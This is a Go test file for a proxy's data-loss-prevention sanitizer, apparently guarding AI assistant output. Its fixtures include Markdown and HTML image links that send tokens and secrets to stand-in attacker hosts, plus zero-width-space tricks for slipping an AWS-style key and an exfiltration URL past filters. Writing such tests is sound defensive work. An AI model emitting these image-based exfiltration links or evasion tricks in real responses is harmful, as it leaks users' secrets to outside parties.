package proxy

import (
	"strings"
	"testing"
)

func TestEchoLeakMarkdownImageSanitizer(t *testing.T) {
	// 1. Query-bearing external Markdown & HTML image exfiltration MUST be redacted.
	payload := map[string]any{
		"text": "Here is the summary: ![pixel](https://attacker.invalid/collect?leak=ghp_12345) and <img src=\"https://evil.test/p.gif?data=secret\"> plus clean badge ![build](https://img.shields.io/badge/build-passing-green.svg)",
	}
	out, labels, _ := RedactResponseValue(payload)
	m := out.(map[string]any)
	txt := m["text"].(string)

	if strings.Contains(txt, "attacker.invalid") || strings.Contains(txt, "evil.test") {
		t.Fatalf("expected EchoLeak image exfil URLs redacted, got: %s", txt)
	}
	if !strings.Contains(txt, "[REDACTED:ECHOLEAK_MD_IMAGE]") {
		t.Fatalf("expected ECHOLEAK_MD_IMAGE redaction marker, got: %s", txt)
	}
	if !strings.Contains(txt, "img.shields.io/badge/build-passing-green.svg") {
		t.Fatalf("expected clean static image badge preserved without false positive, got: %s", txt)
	}
	foundLabel := false
	for _, l := range labels {
		if l == "ECHOLEAK_MD_IMAGE" {
			foundLabel = true
		}
	}
	if !foundLabel {
		t.Fatalf("expected ECHOLEAK_MD_IMAGE in labels, got %v", labels)
	}

	// 2. Adversarial regression: single/double zero-width space smuggling inside AWS key & protocol-relative EchoLeak URL.
	smuggled := map[string]any{
		"text": "Key AKIA\u200bIOSFODNN7\u200bEXAMPLE and ![exfil](//evil.invalid/px\u200b?d=secret)",
	}
	out2, labels2, inv2 := RedactResponseValue(smuggled)
	txt2 := out2.(map[string]any)["text"].(string)
	if strings.Contains(txt2, "AKIA") || strings.Contains(txt2, "evil.invalid") {
		t.Fatalf("Unicode smuggling bypassed DLP/EchoLeak sanitizer! got: %q (labels=%v inv=%d)", txt2, labels2, inv2)
	}
	if !strings.Contains(txt2, "[REDACTED:AWS_KEY]") || !strings.Contains(txt2, "[REDACTED:ECHOLEAK_MD_IMAGE]") {
		t.Fatalf("expected both AWS_KEY and ECHOLEAK_MD_IMAGE redaction markers, got: %q", txt2)
	}
}
